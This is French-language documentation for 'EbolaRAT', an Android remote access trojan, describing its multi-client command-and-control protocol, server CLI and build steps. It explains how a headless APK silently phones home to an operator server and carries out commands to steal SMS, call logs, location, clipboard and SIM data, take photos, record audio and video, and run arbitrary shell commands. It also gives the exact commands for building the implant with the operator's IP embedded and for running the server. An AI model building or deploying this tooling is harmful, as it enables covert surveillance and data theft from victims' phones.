# EbolaRAT — Mode Multi-Client (Documentation)

Ce document décrit l'implémentation du mode **multi-client** permettant à un même
APK installé sur plusieurs appareils Android de se connecter simultanément au
serveur, chaque connexion disposant de son propre terminal de gestion isolé.

---

## 1. Architecture

### 1.1 Vue d'ensemble

```
+---------------------+      TCP (frame JSON)      +---------------------------+
|   Appareil Android 1  | <==========================> |  Serveur Python          |
|   (APK unique)        |                          |  MultiClientServer        |
+---------------------+      TCP (frame JSON)      |  - SessionManager         |
                                                   |  - ClientSession (xN)     |
+---------------------+      TCP (frame JSON)      |  - CommandRouter          |
|   Appareil Android 2  | <==========================> |  - Reaper d'inactivite    |
|   (APK unique)        |                          +---------------------------+
+---------------------+                                         |
                                                   +------------v------------+
                                                   |  CLI operateur (serveur)|
                                                   |  sessions / use / bye   |
                                                   |  logs / raw / active    |
                                                   +-------------------------+
```

### 1.2 Composants côté serveur

| Classe | Fichier | Rôle |
|--------|---------|------|
| `MultiClientServer` | `multiclient_server.py` | Serveur principal. Boucle `accept()`, lance une `ClientSession` par connexion, thread reaper d'inactivité, thread heartbeat (ping/pong), CLI opérateur. |
| `SessionManager` | `multiclient_server.py` | Registre thread-safe : `Map<sessionId, ClientSession>` + `Map<clientId, sessionId>`. `add/bind_client/get/get_by_client/remove/list/count`. |
| `ClientSession` | `multiclient_server.py` | Une connexion client isolée : socket, `clientId`, `sessionId`, état, `connected_at`, `last_activity` (rafraîchi uniquement à la **réception** d'une frame), `history` (logs propres), thread lecteur, verrou d'envoi, `send_ping()`. |
| `CommandRouter` | `multiclient_server.py` | Route les frames reçues vers le bon terminal / affiche les réponses dans le terminal actif. Ignore `pong` (heartbeat). |

Bornes de sécurité : `MAX_SESSIONS` (500), `MAX_HEADER_SIZE` (1 MiB),
`MAX_PAYLOAD_SIZE` (16 MiB), `HANDSHAKE_TIMEOUT` (15 s), `IDLE_TIMEOUT` (600 s
par défaut, env `EBOLARAT_IDLE_TIMEOUT`), `HEARTBEAT_INTERVAL` (30 s, env
`EBOLARAT_HEARTBEAT_INTERVAL`), `RECONNECT_GRACE` (30 s, env
`EBOLARAT_RECONNECT_GRACE`). `TCP_NODELAY` et `SO_KEEPALIVE` activés sur
chaque socket acceptée.

### 1.3 Composants côté Android

| Classe | Fichier | Rôle |
|--------|---------|------|
| `DeviceIdManager` | `DeviceIdManager.java` (nouveau) | Génère un UUID au premier lancement, le persiste dans `SharedPreferences`. Un deviceId par appareil, indépendant de l'APK. |
| `JsonFrame` | `JsonFrame.java` (nouveau) | Encodage/décodage des frames `[4 octets len][header JSON][payload]`. |
| `TcpClient` | `TcpClient.java` (nouveau) | Remplace `tcpConnection` pour le nouveau protocole. Connexion + handshake + stockage du `sessionId` + lecture de frames en arrière-plan + dispatch + reconnexion automatique avec backoff/jitter, timeout de lecture 90 s, `SO_KEEPALIVE`, réponse `pong` aux `ping`, fermeture sur `hello-nack`. |
| `MainActivity` | `MainActivity.java` (modifié) | Lance `mainService` (foreground) puis `finish()`. Reste headless. |
| `mainService` | `mainService.java` (modifié) | Démarre `TcpClient` dans un thread dédié (garde anti-doublon), `START_STICKY`, `startForeground()` avec notification (obligatoire Android 8+). |
| `CameraPreview` | `Payloads/CameraPreview.java` (modifié) | Ajout d'un `PhotoCallback` pour renvoyer l'image via une frame (`takepic-image`) sans écrire en brut sur la socket. L'ancien `startUp(int, OutputStream)` est conservé pour le legacy. |
| `config` | `config.java` (modifié) | Ajout de `TOKEN` (token partagé optionnel). |
| `tcpConnection` | `tcpConnection.java` | **Conservé** pour compatibilité legacy (mono-client, texte brut). Non supprimé. |

### 1.4 Thread-safety

- Serveur : `SessionManager` protège ses deux `Map` par un `threading.Lock`.
  Chaque `ClientSession` possède un verrou d'envoi unique (`_send_lock`) ; le
  thread écrivain redondant a été retiré. Un verrou global `_PRINT_LOCK`
  sérialise les affichages des threads lecteurs et du CLI.
- Android : `TcpClient` utilise `volatile running`, un seul thread de lecture,
  et `sendResponse` est `synchronized` (les callbacks photo/shell peuvent
  écrire depuis un autre thread).

---

## 2. Protocole de communication

### 2.1 Format de frame

```
[4 octets : longueur du header JSON, big-endian (unsigned int)]
[N octets : header JSON UTF-8]
[M octets : payload optionnel (binaire ou texte)]
```

Exemple de header JSON :
```json
{
  "clientId": "<deviceId UUID>",
  "sessionId": "<UUID de la session>",
  "action": "hello",
  "type": "command",
  "payloadLength": 0,
  "ts": 1735000000000
}
```

### 2.2 Handshake (obligatoire à la connexion, timeout 15 s)

Le client envoie une frame `action="hello"` dont le **payload** est le JSON
d'identification :
```json
{"clientId":"<deviceId>","action":"hello",
 "info":{"model":"...","sdk":"...","manufacturer":"...","brand":"..."},
 "token":"<optionnel>"}
```

Le serveur répond :
```json
{"clientId":"<deviceId>","sessionId":"<uuid>","action":"hello-ack","type":"ack",
 "payloadLength":0,"extra":{"status":"ok","sessionId":"<uuid>"}}
```

Le client stocke le `sessionId` de `hello-ack` et l'inclut ensuite dans toutes
ses frames. Le serveur lit `info`/`token` dans le payload du hello (fallback
header).

**Auth token optionnelle** : si le serveur est lancé avec `--token` ou
`EBOLARAT_TOKEN`, le hello doit contenir le même `token`, sinon
`hello-nack` + fermeture. Avec un token valide, une reconnexion du même
`clientId` remplace l'ancienne session (kick légitime).

**Reconnexion sans token (session zombie)** : si un `clientId` est déjà
connecté mais que sa session n'a reçu aucune frame depuis plus de
`RECONNECT_GRACE` (30 s par défaut, env `EBOLARAT_RECONNECT_GRACE`), elle est
considérée **zombie** (client disparu sans fin propre) : le serveur ferme
l'ancienne session et accepte la nouvelle. Si la session existante est encore
fraîche (< `RECONNECT_GRACE`), la nouvelle connexion reçoit `hello-nack` et
est fermée. Le client Android, à la réception de `hello-nack`, ferme sa socket
et repasse dans sa boucle de reconnexion.

### 2.3 Routage des commandes

- Le serveur envoie toujours **`action="cmd"`** avec la **ligne de commande
  complète dans le payload** (ex: `payload="getSMS inbox"`).
- Le client Android dérive l'action du premier mot du payload pour dispatcher
  (`getSMS` → `getsms`, `takepic 0` → `takepic`, etc.).
- Chaque réponse est encapsulée dans une frame avec le `clientId` et le
  `sessionId` de la session.

### 2.4 Actions supportées

| Action (dérivée) | Réponse | Remarque |
|------------------|---------|----------|
| `hello` / `hello-ack` | ack | handshake + sessionId |
| `hello-nack` | fermeture socket | token invalide ou clientId déjà connecté (session fraîche) |
| `ping` / `pong` | `pong` | heartbeat serveur ↔ client ; `pong` n'est pas affiché/logué |
| `deviceInfo` | `deviceinfo` | infos appareil |
| `getIP` | `getip` | adresse IP |
| `getMACAddress` | `getmacaddress` | adresse MAC |
| `getSimDetails` | `getsimdetails` | détails SIM |
| `getClipData` | `getclipdata` | presse-papiers |
| `getLocation` | `getlocation` + `getlocation-result` | géolocalisation |
| `camList` | `camlist` | liste caméras |
| `vibrate <n>` | `vibrate` | |
| `getSMS inbox\|sent` | `getsms` + `getsms-data` | |
| `getCallLogs` | `getcalllogs` + `getcalllogs-data` | |
| `startAudio` / `stopAudio` | `startaudio` / `stopaudio` | Intent service |
| `startVideo <id>` / `stopVideo` | `startvideo` / `stopvideo` | Intent service |
| `shell` | `shell` + `shell-result` | shell interactif simplifié |
| `takepic <id>` | `takepic` + `takepic-image` | image base64 dans une frame payload ; sauvegardée dans `Dumps/` |
| `clear` | `clear` | |
| `exit` / `bye` | `bye` | ferme la connexion |
| commande inconnue | `shell-result` | exécutée via `/system/bin/sh` (one-shot) |

### 2.5 Routage côté serveur et logs

- Terminal actif sélectionné par `use <sessionId>` ou `use client <clientId>`.
- Les réponses du terminal actif s'affichent et sont conservées dans
  `session.history` (200 dernières entrées) — **historique isolé par session**.
- `logs <sessionId|client ...|active>` affiche l'historique d'une session.
- Les réponses d'une session non active sont loguées avec son identification.
- Les images (`takepic-image`) sont décodées et sauvegardées dans
  `Dumps/Image_<clientId>_<timestamp>.jpg`.
- **Timeouts** : `HANDSHAKE_TIMEOUT` (15 s) coupe un client qui ne s'identifie
  pas ; le reaper ferme toute session inactive depuis `IDLE_TIMEOUT` (600 s par
  défaut).

### 2.6 Heartbeat et reconnexion robuste

**Heartbeat serveur → client (détection de mort silencieuse)**

- Le serveur envoie `action="ping"` toutes les `HEARTBEAT_INTERVAL` secondes
  (30 s par défaut, env `EBOLARAT_HEARTBEAT_INTERVAL`) aux sessions `ACTIVE`.
- Le client Android répond `action="pong"` (payload vide) avant tout autre
  dispatch. Le `CommandRouter` ignore `pong` : rien n'est affiché ni stocké
  dans l'historique.
- `send_frame` ne rafraîchit **plus** `last_activity` (envoyer ne prouve pas que
  le client est vivant) : seul l'arrivée d'une frame (`pong`, réponse,
  commande…) le rafraîchit. Un client muet voit donc sa session fermée par le
  reaper après `IDLE_TIMEOUT`.
- Côté Android, la socket a un timeout de lecture `READ_TIMEOUT_MS = 90 s`
  (3 intervalles de heartbeat) : si plus rien n'arrive, une
  `SocketTimeoutException` est levée, la socket est fermée et la boucle de
  reconnexion reprend.
- `SO_KEEPALIVE` est activé des deux côtés (serveur et client) et
  `TCP_NODELAY` côté serveur.

**Reconnexion automatique côté Android**

- À chaque connexion : `sessionId = ""`, `handshakeDone = false`, nouvelle
  socket, handshake `hello`.
- En cas d'échec (serveur arrêté, timeout, socket fermée, `hello-nack`),
  attente avant reconnexion : **backoff exponentiel 3 s → 30 s maximum + jitter
  aléatoire 0–2 s** (`RECONNECT_BASE_DELAY_MS = 3000`,
  `RECONNECT_MAX_DELAY_MS = 30000`, 5 paliers max), plafonné par
  `RECONNECT_JITTER_MS = 2000`. Le compteur est **réinitialisé dès que
  `hello-ack` est reçu** (`handshakeDone = true`).
- Si le serveur redémarre (même port/IP), les clients reviennent donc
  automatiquement en au plus ~30 s + jitter, sans intervention. Chaque
  reconnexion crée une nouvelle session côté serveur (nouveau `sessionId`).
- Si une session zombie du même `clientId` est restée côté serveur, elle est
  remplacée après `RECONNECT_GRACE` (voir §2.2) ; sinon le client reçoit
  `hello-nack` et continue ses tentatives avec backoff, ce qui permet aussi le
  cas de deux appareils clonés (même `deviceId`) : le premier connecté reste,
  le second réessaie périodiquement.
- Variables d'environnement serveur : `EBOLARAT_HEARTBEAT_INTERVAL` (défaut
  30 s), `EBOLARAT_RECONNECT_GRACE` (défaut 30 s), `EBOLARAT_IDLE_TIMEOUT`
  (défaut 600 s).

---

## 3. Fichiers modifiés et nouveaux fichiers

### Côté serveur (Python)

| Fichier | Statut | Description |
|---------|--------|-------------|
| `multiclient_server.py` | **Nouveau** | `MultiClientServer`, `SessionManager`, `ClientSession`, `CommandRouter`, framing, reaper, logs, auth token. |
| `ebolarat.py` | **Modifié** | `--shell` lance `MultiClientServer` (multi-client par défaut). `--legacy` garde `get_shell` mono-client. Ajout de `--token`. |
| `test_multiclient.py` | **Nouveau** | Test d'intégration automatisé (3 clients simulés + clients auto-reconnectés, 37 assertions : routage isolé, heartbeat, zombie/hello-nack, redémarrage serveur). |
| `utils.py` | **Non modifié** | Conservé tel quel (helpers existants). |

### Côté Android (Java)

| Fichier | Statut | Description |
|---------|--------|-------------|
| `DeviceIdManager.java` | **Nouveau** | Génération/persistence du `deviceId` UUID dans `SharedPreferences`. |
| `JsonFrame.java` | **Nouveau** | Encodage/décodage des frames protocole. |
| `TcpClient.java` | **Nouveau** | Connexion, handshake, sessionId, dispatch `cmd`, takepic via frame, reconnexion backoff+jitter, timeout lecture 90 s, ping→pong, `hello-nack`. |
| `MainActivity.java` | **Modifié** | Lance `mainService` (foreground) puis `finish()`. |
| `mainService.java` | **Modifié** | Démarre `TcpClient` (garde anti-doublon), `START_STICKY`. |
| `Payloads/CameraPreview.java` | **Modifié** | Ajout du `PhotoCallback` (mode multi-client) ; legacy conservé. |
| `config.java` | **Modifié** | Ajout de `TOKEN`. |
| `AndroidManifest.xml` | **Modifié** | Ajout de `android.permission.FOREGROUND_SERVICE`. |
| `tcpConnection.java` | **Non modifié** | Conservé pour compatibilité legacy mono-client. |

---

## 4. Scénario de test : 3 appareils connectés simultanément

### 4.1 Test automatisé (sans téléphone)

```bash
python test_multiclient.py
```

Le script démarre un serveur sur un port libre, connecte 3 faux clients A/B/C,
et vérifie :
- 3 sessions simultanées + handshake + info appareil ;
- routage isolé (`use client A` → `deviceInfo` reçu par A seul) ;
- historique isolé par session ;
- déconnexion de B sans impact sur A/C ;
- reconnexion de B → nouvelle session, A/C inchangés ;
- heartbeat ping/pong (`HEARTBEAT_INTERVAL` abaissé à 0,5 s) : le client reçoit
  `ping`, répond `pong`, `last_activity` est rafraîchi, `pong` n'apparaît pas
  dans l'historique ;
- doublon frais du même `clientId` → `hello-nack`, session d'origine intacte ;
- session zombie (> `RECONNECT_GRACE`) → remplacée par la nouvelle connexion
  sans token, sans que le `ping` sans réponse ne rafraîchisse `last_activity` ;
- arrêt puis redémarrage du serveur : 3 faux clients avec boucle de
  reconnexion automatique reviennent, reçoivent `hello-ack`, et une commande
  routée vers l'un d'eux aboutit dans sa session.

Résultat attendu : `=== RESULTAT : 37/37 tests passes ===` et code de sortie 0.

### 4.2 Test manuel avec 3 appareils

1. Lancer le serveur :
   ```bash
   python ebolarat.py --shell -i 0.0.0.0 -p 8888
   ```
2. Installer le **même APK** sur 3 appareils Android distincts (A, B, C).
   Chaque appareil génère son propre `deviceId` au premier lancement.
3. Chaque appareil se connecte automatiquement (headless).

| Étape | Action serveur | Résultat attendu |
|-------|---------------|------------------|
| 1 | `sessions` | 3 sessions (clientId A, B, C, IP, modèle, état). |
| 2 | `use client <deviceId_A>` | Terminal actif = A. |
| 3 | `deviceInfo` | Seul A répond ; B et C silencieux. |
| 4 | `use client <deviceId_B>` | Terminal actif = B. |
| 5 | `getLocation` | Seul B répond ; A et C non affectés. |
| 6 | `use client <deviceId_C>` | Terminal actif = C. |
| 7 | `takepic 0` | Seul C envoie l'image (sauvegardée dans `Dumps/`). |
| 8 | `logs active` | Affiche l'historique de C uniquement. |
| 9 | Déconnecter B (mode avion / tuer l'app) | Session B retirée ; A et C restent connectés ; `sessions` affiche 2. |
| 10 | Redémarrer B | B se reconnecte avec un **nouveau sessionId** ; A/C inchangés. |
| 11 | `bye client <deviceId_A>` | Déconnexion propre de A ; B et C connectés. |
| 12 | Arrêter puis relancer le serveur | B et C (et A s'il est relancé) retentent automatiquement et reviennent avec un nouveau `sessionId` en ~3–32 s. |

Note : en mode `shell`, taper `exit` au CLI arrête le **serveur** ; pour quitter
le shell du client, utiliser `raw exit`.

---

## 5. Lancement

### Serveur
```bash
# Mode multi-client (par défaut, recommandé)
python ebolarat.py --shell -i <IP> -p <PORT>

# Avec authentification par token (le client doit avoir le même config.TOKEN)
python ebolarat.py --shell -i <IP> -p <PORT> --token <SECRET>
# ou
set EBOLARAT_TOKEN=<SECRET>   (Windows)
export EBOLARAT_TOKEN=<SECRET> (Linux)

# Timeout d'inactivite (secondes, defaut 600)
set EBOLARAT_IDLE_TIMEOUT=300

# Heartbeat ping/pong (secondes, defaut 30)
set EBOLARAT_HEARTBEAT_INTERVAL=30

# Grace avant remplacement d'une session zombie sans token (secondes, defaut 30)
set EBOLARAT_RECONNECT_GRACE=30

# Mode legacy mono-client (texte brut, ancien protocole)
python ebolarat.py --shell --legacy -i <IP> -p <PORT>

# Avec ngrok (note : lance encore le get_shell legacy via utils.build)
python ebolarat.py --shell --ngrok -p <PORT>
```

### Commandes CLI serveur
```
sessions                  Liste les clients connectes
use <sessionId>           Selectionne un terminal actif
use client <clientId>     Selectionne un terminal par clientId
bye <sessionId>           Deconnecte un client
bye client <clientId>     Deconnecte un client par clientId
active                    Affiche le terminal actif
logs [sessionId|active]   Historique isole d'une session
raw <commande>            Envoie une commande reservee (ex: help, clear, exit) au client
clear                     Efface l'ecran
exit / quit               Arrete le serveur
<commande>                Envoie la commande au terminal actif
```

### Android
```bash
# Compilation directe du projet Android_Code (plus besoin de Compiled_apk)
python ebolarat.py --build -i <IP> -p <PORT> -o app.apk

# Avec token embarque dans l'APK (config.TOKEN) pour l'auth serveur
python ebolarat.py --build -i <IP> -p <PORT> -o app.apk --token <SECRET>
```

- Depuis la mise a jour Gradle (AGP 8.5, Gradle 8.9, compileSdk 34), `--build`
  compile **`Android_Code`** directement avec Gradle : l'IP, le port, l'icone
  (et `--token` si fourni) sont injectes dans `config.java`, l'APK est copie
  vers `-o`, puis `config.java` est restaure.
- Prerequis : **JDK 17** et un **SDK Android** (plateforme 34 + build-tools).
  `ANDROID_HOME` / `ANDROID_SDK_ROOT`, `C:\android-sdk` ou
  `%LOCALAPPDATA%\Android\Sdk` sont detectes automatiquement.
- L'APK produit est un APK **debug** deja signe (installable directement).
- L'ancienne methode apktool (`Compiled_apk/smali/.../config.smali`) reste
  utilisee si le dossier `Compiled_apk` existe ; sinon le build passe par Gradle
  (c'etait la cause de l'erreur `No such file or directory: Compiled_apk\...`).
- Le meme APK s'installe sur tous les appareils ; chaque appareil s'identifie par son propre `deviceId`.

---

## 6. Notes et limites connues

- Le mode **legacy** (`--legacy`) conserve l'ancien comportement mono-client
  texte brut. Le protocole multi-client n'est **pas** compatible avec lui.
- Le shell interactif multi-client est simplifié : chaque commande est exécutée
  via un processus `/system/bin/sh` one-shot (pas de session shell persistante
  ni de transfert `getFile`/`putFile`).
- `getFile`/`putFile` du shell legacy ne sont pas portés dans le mode
  multi-client.
- Le mode `--ngrok` passe encore par `utils.build` qui appelle `get_shell`
  (legacy) ; à basculer sur `MultiClientServer` si nécessaire.
- L'UI côté appareil reste **headless**. Les terminaux sont pilotés depuis la
  CLI serveur.
- TLS non activé (TCP en clair) ; l'auth par token partagé est optionnelle.
